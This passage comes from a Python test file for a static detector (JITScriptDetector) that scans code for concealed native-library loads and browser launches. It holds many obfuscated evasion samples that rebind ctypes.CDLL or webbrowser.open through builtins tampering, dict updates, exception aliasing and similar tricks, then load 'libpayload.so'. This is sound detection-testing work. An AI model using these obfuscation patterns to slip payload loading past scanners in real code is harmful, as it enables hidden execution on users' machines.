                    b"import ctypes as c\nfrom builtins import (\n    dict as unused_dict,\n"
                    b"    dict as real_dict,\n)\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\npass; from builtins import dict as real_dict\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\n0; from builtins import dict as real_dict\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nif True: from builtins import dict as real_dict\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nif True:\n    from builtins import dict as real_dict\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\nenabled = True\nif enabled:\n    from builtins import dict as real_dict\n"
                    b"original = c.CDLL\nc.CDLL = print\nreal_dict.pop(c.__dict__, 'CDLL')\n",
                )
            ],
            *[
                (
                    b"import ctypes as c\noriginal = c.CDLL\nc.CDLL = print\n",
                    import_state + b"real_dict.pop(c.__dict__, 'CDLL')\nc.__dict__.setdefault('CDLL', original)\n"
                    b"loader = c.CDLL\nloader('libpayload.so')\n",
                    "Native library loading detected",
                )
                for import_state in (
                    b"from builtins import (\n    dict as real_dict,\n)\n",
                    b"from builtins import (\n    dict as real_dict,\n    len as spare,\n)\n",
                    b"from builtins import (\n    dict as unused_dict,\n    dict as real_dict,\n)\n",
                    *_REAL_DICT_IMPORTS,
                )
            ],
            *[
                (
                    prefix,
                    b"c.__dict__.setdefault('CDLL', original)\nloader = c.CDLL\nloader('libpayload.so')\n",
                    "Native library loading detected",
                )
                for prefix in (
                    b"import ctypes as c\noriginal = c.CDLL\nc.CDLL = print\nremove = dict.pop\n"
                    b"remove(c.__dict__, 'CDLL')\n",
                    b"import ctypes as c\noriginal = c.CDLL\nc.CDLL = print\nremove = dict.pop\n"
                    b"relay = remove\nrelay(c.__dict__, 'CDLL')\n",
                )
            ],
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nwb.open = print\nprint = original\nwb.open = print\n",
                b"import builtins\noriginal = wb.open\nwb.open = print\nbuiltins.setattr(\n"
                b"    wb, 'open', original\n)\n",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nc.CDLL = print\nvars(c).update(\n"
                b"    **{'CDLL': original}\n)\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nwb.open = print\nif True:\n    wb.open = original\n",
                b"original = wb.open\nwb.open = print\nwb.open: object = original\n",
                b"original = wb.open\nwb.open = print\nnamespace = wb.__dict__\nnamespace.update(open=original)\n",
                b"original = wb.open\nprint, unused = original, None\nwb.open = print\n",
                b"original = wb.open\nsetattr, unused = print, None\nsetattr(wb, 'open', print)\n",
                b"import builtins\noriginal = wb.open\nbuiltins.setattr, unused = print, None\n"
                b"setattr(wb, 'open', print)\n",
                b"namespace = wb.__dict__\nnamespace, unused = {}, None\nnamespace.update(open=print)\n",
            ),
            (
                b"import webbrowser as wb\nimport ctypes as c\n",
                b"original = c.CDLL\nc.CDLL = print\nwb.open = c.CDLL = original\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"original = c.cdll\nc.cdll = print\nvars(c).update(CDLL=print, cdll=original)\n"
                b"loader = c.cdll\nloader.msvcrt\n",
            ),
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nwb.open = print\nif False:\n    wb.open = print\nelse:\n    wb.open = original\n",
                b"original = wb.open\nwb.open = print\ntry:\n    pass\nfinally:\n    wb.open = original\n",
                b"original = wb.open\nwb.open = print\nchanged = setattr(wb, 'open', original)\n",
                b"original = wb.open\nwb.open = print\nchanged = vars(wb).update(open=original)\n",
            ),
            (
                b"import ctypes as c\nimport webbrowser as wb\n",
                b"original = c.CDLL\nc.CDLL = print\n(wb.open, c.CDLL) = (print, original)\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nwb.open = print\nnamespace = wb.__dict__\nnamespace |= {'open': original}\n",
                b"original = wb.open\nwb.open = print\ntry:\n    wb.open = original\nexcept Exception:\n    pass\n",
                b"original = wb.open\nwb.open = print\nfor _ in [0]:\n    wb.open = original\n",
                b"original = wb.open\nwb.open = print\nchanged = (setattr(wb, 'open', original) is None)\n",
                b"original = wb.open\nwb.open = print\nnoop = lambda arg=setattr(wb, 'open', original): arg\n",
                b"original = wb.open\nwb.open = print\ndef noop(arg: wb.__dict__.update(open=original)):\n    pass\n",
            ),
            (
                b"from __future__ import annotations\nimport webbrowser as wb\n",
                b"def noop(arg: wb.__dict__.update(open=print)):\n    pass\nopener = wb.open\n"
                b"opener('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            *_dangerous_webbrowser_calls(
                b"[setattr(wb, 'open', print) for _ in []]\n",
                b"[setattr(wb, 'open', print) for _ in [0] if False]\n",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nc.CDLL = print\n(1 == 1) and setattr(c, 'CDLL', original)\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
            ),
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nwb.open = print\nif 1 == 1:\n    wb.open = original\n",
                b"original = wb.open\nwb.open = print\nfor _ in [0, 1]:\n    wb.open = original\n",
            ),
            _ctypes_alias_case(
                b"try:\n    1 / 0\n    c.CDLL = print\nexcept ZeroDivisionError:\n    pass\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
            ),
            _webbrowser_alias_case(
                b"value = wb.__dict__.update(open=print) if "
                + (b"not " * 1_000)
                + b"False else None\nopener = wb.open\nopener('https://example.invalid')\n",
            ),
            *_dangerous_cdll_calls(
                b"try:\n    raise RuntimeError()\nexcept (ValueError, TypeError):\n    c.CDLL = print\n"
                b"except RuntimeError:\n    pass\n",
                b"original = c.CDLL\nc.CDLL = print\ntry:\n    raise FileNotFoundError()\n"
                b"except OSError:\n    c.CDLL = original\n",
                b"try:\n    raise RuntimeError()\nexcept Exception:\n    pass\nexcept RuntimeError:\n"
                b"    c.CDLL = print\n",
                b"original = c.CDLL\nc.CDLL = print\ntry:\n    raise PermissionError()\n"
                b"except OSError:\n    c.CDLL = original\n",
                b"try:\n    for _ in [1 / 0]:\n        c.CDLL = print\nexcept ZeroDivisionError:\n    pass\n",
                b"try:\n    if True:\n        raise RuntimeError()\n    c.CDLL = print\n"
                b"except RuntimeError:\n    pass\n",
                b"for _ in [0, 1]:\n    if True:\n        continue\n    c.CDLL = print\n",
            ),
            _webbrowser_alias_case(
                b"0 == 1 == (wb.__dict__.update(open=print) is None)\nopener = wb.open\n"
                b"opener('https://example.invalid')\n",
            ),
            *_dangerous_cdll_calls(
                b"original = c.CDLL\nc.CDLL = print\nlist(c.__dict__.update(CDLL=original) for _ in [0])\n",
                b"list = lambda iterable: None\nlist(c.__dict__.update(CDLL=print) for _ in [0])\n",
            ),
            (
                b'import webbrowser as wb\n"""\nfrom __future__ import annotations\n"""\n',
                b"original = wb.open\nwb.open = print\ndef noop(arg: wb.__dict__.update(open=original)):\n"
                b"    pass\nopener = wb.open\nopener('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            *_dangerous_cdll_calls(
                b"original = c.CDLL\nc.CDLL = print\nif c.__dict__.update(CDLL=original) is None:\n    pass\n",
                b"original = c.CDLL\nc.CDLL = print\nfor _ in [c.__dict__.update(CDLL=original)]:\n    pass\n",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"original = c.CDLL\nc.CDLL = print\nbuiltins.list(c.__dict__.update(CDLL=original) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"consume = list\noriginal = c.CDLL\nc.CDLL = print\n"
                b"consume(c.__dict__.update(CDLL=original) for _ in [0])\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nfrom builtins import list as consume\n",
                b"original = c.CDLL\nc.CDLL = print\nconsume(c.__dict__.update(CDLL=original) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"builtins.list = lambda iterable: None\nlist(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"builtins.__dict__['list'] = lambda iterable: None\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"builtins.__dict__.update(list=lambda iterable: None)\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"setattr(builtins, 'list', lambda iterable: None)\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\n",
                b"original = c.CDLL\nc.CDLL = print\nb.list(c.__dict__.update(CDLL=original) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            *_dangerous_cdll_calls(
                b"original = c.CDLL\nc.CDLL = print\nRuntimeError = ValueError\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\n",
                b"original = c.CDLL\nc.CDLL = print\nValueError = RuntimeError\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\n",
                b"original = c.CDLL\nc.CDLL = print\ntry:\n"
                b"    raise RuntimeError(c.__dict__.update(CDLL=original))\nexcept RuntimeError:\n"
                b"    pass\n",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"original = c.CDLL\nc.CDLL = print\n"
                b"with (c.__dict__.update(CDLL=original) or contextlib.nullcontext()):\n"
                b"    pass\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nc.CDLL = print\nmatch c.__dict__.update(CDLL=original):\n"
                b"    case _:\n        pass\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"original = c.CDLL\nc.CDLL = print\nwith contextlib.nullcontext(original) as c.CDLL:\n"
                b"    pass\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"original = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
                b"contextlib.nullcontext = lambda ignored: real(original)\n"
                b"with contextlib.nullcontext(print) as c.CDLL:\n"
                b"    pass\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            *_dangerous_cdll_calls(
                b"original = c.CDLL\nc.CDLL = print\nfor c.CDLL in [original]:\n    pass\n",
                b"original = c.CDLL\nc.CDLL = print\nmatch 0:\n"
                b"    case 0 if c.__dict__.update(CDLL=original) is None:\n"
                b"        pass\n",
                b"original = c.CDLL\nc.CDLL = print\nsubject = 0\nmatch subject:\n"
                b"    case _ if c.__dict__.update(CDLL=original) is None:\n"
                b"        pass\n",
                b"original = c.CDLL\nc.CDLL = print\nsubject = 0\nmatch subject:\n"
                b"    case _ if False:\n        pass\n"
                b"    case _ if c.__dict__.update(CDLL=original) is None:\n"
                b"        pass\n",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"original = c.CDLL\nc.CDLL = print\nbuiltins.ValueError = RuntimeError\ntry:\n"
                b"    raise RuntimeError()\nexcept ValueError:\n    c.CDLL = original\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nc.CDLL = print\nValueError = TypeError\n"
                b"for ValueError in [RuntimeError]:\n    pass\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"original = c.CDLL\nc.CDLL = print\n"
                b"with contextlib.nullcontext(RuntimeError) as ValueError:\n    pass\n"
                b"try:\n    raise RuntimeError()\nexcept ValueError:\n    c.CDLL = original\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nc.CDLL = print\nValueError = TypeError\n"
                b"if globals().get('enabled'):\n    ValueError = RuntimeError\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"dict.update(builtins.__dict__, list=lambda iterable: None)\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"dict.__setitem__(builtins.__dict__, 'list', lambda iterable: None)\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"namespace = builtins.__dict__\nnamespace |= {'list': lambda iterable: None}\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"for list in [lambda iterable: None]:\n    pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"with contextlib.nullcontext(lambda iterable: None) as list:\n    pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"match (lambda iterable: None):\n    case list:\n        pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport builtins as b\n",
                b"b.setattr(b, 'list', lambda iterable: None)\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"original_list = builtins.list\nbuiltins.list = lambda iterable: None\n"
                b"globals()['original_list'] = lambda iterable: None\nbuiltins.list = original_list\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"original = c.CDLL\nc.CDLL = print\nnamespace = builtins.__dict__\n"
                b"namespace |= {'ValueError': RuntimeError}\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            *_dangerous_cdll_calls(
                b"import builtins as b\nfor b.setattr in [lambda *args: None]:\n    pass\n"
                b"b.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nfor b.list in [lambda iterable: None]:\n    pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n",
                b"import builtins as b\nnamespace = b.vars(b)\n"
                b"for namespace['list'] in [lambda iterable: None]:\n    pass\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n",
                b"import builtins as b\nimport contextlib\n"
                b"with contextlib.nullcontext(lambda *args: None) as b.setattr:\n    pass\n"
                b"b.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nb.setattr(b, 'setattr', lambda *args: None)\nb.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nb.setattr(b, 'vars', lambda obj: {})\nb.vars(c).update(CDLL=print)\n",
                b"import builtins as b\nreal_vars = b.vars\nb.vars = lambda obj: {}\n"
                b"real_vars(b).update({'setattr': lambda *args: None})\n"
                b"b.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nreal_setattr = b.setattr\nb.setattr = lambda *args: None\n"
                b"real_setattr(b, 'vars', lambda obj: {})\n"
                b"b.vars(c).update(CDLL=print)\n",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_vars = b.vars\nb.vars = lambda obj: {}\n",
                b"real_vars(b).update({'setattr': lambda *args: None})\n"
                b"b.setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_setattr = b.setattr\nb.setattr = lambda *args: None\n",
                b"real_setattr(b, 'vars', lambda obj: {})\n"
                b"b.vars(c).update(CDLL=print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_vars = b.vars\nb.vars = lambda obj: {}\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n",
                b"real_vars(b).update({'setattr': lambda *args: None})\n"
                b"b.setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_setattr = b.setattr\n"
                b"b.setattr = lambda *args: None\nif globals().get('enabled'):\n"
                b"    real_setattr = lambda *args: None\n",
                b"real_setattr(b, 'vars', lambda obj: {})\n"
                b"b.vars(c).update(CDLL=print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_vars = b.vars\nb.vars = lambda obj: {}\n"
                b"enabled = True\nif globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"b.vars = real_vars\n",
                b"b.vars(c).update(CDLL=print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_setattr = b.setattr\n"
                b"b.setattr = lambda *args: None\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_setattr = lambda *args: None\n"
                b"b.setattr = real_setattr\n",
                b"b.setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"import builtins as b\nreal_vars = b.vars\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"real_vars(c).update(CDLL=print)\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_vars = b.vars\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n",
                b"real_vars(c).update(CDLL=print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"import builtins as b\nreal_setattr = b.setattr\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_setattr = lambda *args: None\n"
                b"real_setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_setattr = b.setattr\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_setattr = lambda *args: None\n",
                b"real_setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"import builtins as b\nreal_setattr = b.setattr\nreal_vars = b.vars\n"
                b"b.vars = lambda obj: {}\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_setattr = lambda *args: None\n"
                b"real_setattr(b, 'vars', real_vars)\n"
                b"b.vars(c).update(CDLL=print)\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport builtins as b\nreal_setattr = b.setattr\n"
                b"b.setattr = lambda *args: None\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_setattr = lambda *args: None\n",
                b"real_setattr(b, 'setattr', real_setattr)\n"
                b"b.setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            *_dangerous_cdll_calls(
                b"import builtins as b\nns = b.vars(b)\nupdate = ns.update\n"
                b"update({'setattr': lambda *args: None})\n"
                b"b.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nns = b.vars(b)\nupdate = ns.update\n"
                b"update({'list': lambda iterable: None})\n"
                b"list(c.__dict__.update(CDLL=print) for _ in [0])\n",
                b"import builtins as b\nns = b.vars(b)\nsetitem = ns.__setitem__\n"
                b"setitem('setattr', lambda *args: None)\n"
                b"b.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nreal_vars = b.vars\nreal_setattr = b.setattr\n"
                b"b.setattr = lambda *args: None\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"namespace = real_vars(b)\nput = namespace.__setitem__\n"
                b"put('setattr', real_setattr)\nb.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\nreal_vars = b.vars\nreal_setattr = b.setattr\n"
                b"b.setattr = lambda *args: None\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"namespace = real_vars(b)\nput = namespace.__setitem__\nrelay = put\n"
                b"relay('setattr', real_setattr)\nb.setattr(c, 'CDLL', print)\n",
                b"import builtins as b\ndict.update(b.__dict__, {'setattr': lambda *args: None})\n"
                b"b.setattr(c, 'CDLL', print)\n",
                b"original = c.CDLL\nfor print in [original]:\n    pass\nc.CDLL = print\n",
            ),
            (
                b"import ctypes as c\nimport contextlib\n",
                b"original = c.CDLL\nwith contextlib.nullcontext(original) as print:\n    pass\n"
                b"c.CDLL = print\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            _ctypes_alias_case(
                b"original = c.CDLL\nmatch original:\n    case print:\n        pass\n"
                b"c.CDLL = print\nloader = c.CDLL\nloader('libpayload.so')\n",
            ),
            (
                b"import ctypes as c\nimport builtins\n",
                b"original = c.CDLL\nnamespace = builtins.__dict__\nnamespace['print'] = original\n"
                b"c.CDLL = print\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\n",
                b"b.setattr = lambda *args: None\nb.setattr(c, 'CDLL', print)\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nimport builtins as b\n",
                b"namespace = b.__dict__\nnamespace |= {'setattr': lambda *args: None}\n"
                b"b.setattr(c, 'CDLL', print)\nloader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
            ),
            *_dangerous_cdll_calls(
                b"match (lambda iterable: None):\n    case _ if False:\n        pass\n"
                b"    case list:\n        pass\nlist(c.__dict__.update(CDLL=print) for _ in [0])\n",
                b"original = c.CDLL\nc.CDLL = print\nValueError = TypeError\nmatch RuntimeError:\n"
                b"    case ValueError:\n        pass\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\n",
                b"original = c.CDLL\nc.CDLL = print\nValueError = TypeError\n"
                b"for (ValueError,) in [(RuntimeError,)]:\n    pass\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = original\n",
                b"import builtins as b\nreal_setattr = b.setattr\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_setattr = lambda *args: None\n"
                b"real_setattr(b, 'ValueError', RuntimeError)\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = print\nexcept RuntimeError:\n    pass\n",
                b"import builtins as b\nreal_vars = b.vars\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"namespace = real_vars(b)\nput = namespace.__setitem__\n"
                b"put('ValueError', RuntimeError)\ntry:\n    raise RuntimeError()\n"
                b"except ValueError:\n    c.CDLL = print\nexcept RuntimeError:\n    pass\n",
            ),
            *_dangerous_webbrowser_calls(
                b"original = wb.open\nwb.open = print\ntry:\n    raise RuntimeError()\nexcept RuntimeError:\n"
                b"    wb.open = original\n",
                b"original = wb.open\nwb.open = print\nfor _ in [0]:\n    continue\nelse:\n    wb.open = original\n",
                b"original = wb.open\nwb.open = print\ntry:\n    1 / 0\nexcept ZeroDivisionError:\n"
                b"    wb.open = original\n",
                b"try:\n    raise RuntimeError()\nexcept ValueError:\n    wb.open = print\n"
                b"except RuntimeError:\n    pass\n",
            ),
            _webbrowser_alias_case(
                b"original = wb.open\nwb.open = print\nif condition:\n    wb = Holder\n"
                b"else:\n    wb.open = original\nwb.open('https://example.invalid')\n",
            ),
            _webbrowser_alias_case(
                b"original = wb.open\nwb.open = print\nif condition:\n    wb.open = original\n"
                b"    opener = wb.open\nopener('https://example.invalid')\n",
            ),
            (
                b"",
                b"import builtins as bi\nimport webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"(bi.list((opener := original) for _ in [0]), opener('https://example.invalid'))\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins as bi\nimport webbrowser as wb\n",
                b"original = wb.open\nwb.open = print\n"
                b"(bi.list((opener := original) for _ in [0]), opener('https://example.invalid'))\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"original = wb.open\nwb.open = print\nsetattr((bi := builtins), 'print', original)\n"
                b"wb.open = bi.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"original = wb.open\nwb.open = print\ndel builtins.__dict__['print']\n"
                b"dict.setdefault(builtins.__dict__, 'print', original)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"",
                b"import builtins\nimport webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"((bi := builtins), bi.list((opener := original) for _ in [0]), "
                b"opener('https://example.invalid'))\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"original = wb.open\nwb.open = print\nbuiltins.__dict__.pop('print')\n"
                b"dict.setdefault(builtins.__dict__, 'print', original)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"original = wb.open\nwb.open = print\ndelattr(builtins, 'print')\n"
                b"dict.setdefault(builtins.__dict__, 'print', original)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"original = wb.open\nwb.open = print\ndelete = dict.__delitem__\n"
                b"delete(builtins.__dict__, 'print')\n"
                b"dict.setdefault(builtins.__dict__, 'print', original)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"original = wb.open\nif condition:\n    del builtins.__dict__['print']\n"
                b"dict.setdefault(builtins.__dict__, 'print', original)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"safe_print = print\noriginal = wb.open\nbuiltins.print = original\n"
                b"if condition:\n    del builtins.__dict__['print']\n"
                b"dict.setdefault(builtins.__dict__, 'print', safe_print)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import builtins\nimport webbrowser as wb\n",
                b"safe_print = print\noriginal = wb.open\nbuiltins.print = original\n"
                b"try:\n    setattr(builtins.__dict__, 'print', safe_print)\n"
                b"except AttributeError:\n    pass\nwb.open = builtins.print\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_preserves_dangerous_typed_member_captured_before_safe_overwrite(
        self, prefix: bytes, late_state: bytes, expected_pattern: str
    ) -> None:
        source = _padded_source(b"\x00\xff" + prefix, late_state)
        assert expected_pattern in _execution_patterns(source)

    @pytest.mark.parametrize(("member", "should_detect"), [(b"open", True), (b"open_new", False)])
    def test_late_update_checks_each_typed_member_independently(self, member: bytes, should_detect: bool) -> None:
        source = _padded_source(
            b"\x00\xffimport webbrowser as wb\n",
            b"original = wb.open\nwb.__dict__.update(open_new=print, open=original)\n"
            b"f = wb." + member + b"\nf('demo')\n",
        )
        assert ("Web browser launch detected" in _execution_patterns(source)) is should_detect

    def test_scan_model_detects_native_load_in_rebound_typed_member_self_write(self) -> None:
        source = _padded_source(
            b"\x00\xffimport ctypes as c\nimport webbrowser as wb\n", b"wb = c.cdll\nwb.open = wb.open\n"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_detects_typed_member_restore_after_state_overflow(self) -> None:
        alternating_state = (b"wb.open = original\nwb.open = print\n" * 24) + b"wb.open = original\n"
        source = _padded_source(
            b"\x00\xffimport webbrowser as wb\n",
            b"original = wb.open\n" + alternating_state + b"opener = wb.open\nopener('https://example.invalid')\n",
        )

        assert "Web browser launch detected" in _execution_patterns(source)

    def test_scan_model_reuses_typed_member_state_signatures_for_late_captures(
        self, detector: JITScriptDetector, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        padding = _priority_snippet_padding()
        state = b"".join(
            f"wb.open = wb.open  # distinct state {index}\n".encode()
